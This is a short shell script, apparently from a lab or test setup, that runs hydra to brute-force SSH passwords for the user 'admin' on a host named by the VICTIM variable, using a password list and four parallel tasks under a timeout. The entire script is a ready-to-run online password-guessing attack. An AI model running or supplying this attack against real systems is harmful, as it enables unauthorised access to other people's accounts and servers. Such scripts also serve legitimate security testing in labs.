#!/bin/sh
# SSH password brute force with hydra (4 parallel tasks) against user admin.
set -u
T=${VICTIM:?VICTIM not set}
timeout "${BRUTE_SECONDS:-90}" hydra -I -q -l admin -P /lab/passwords.txt -t 4 "ssh://$T" || true
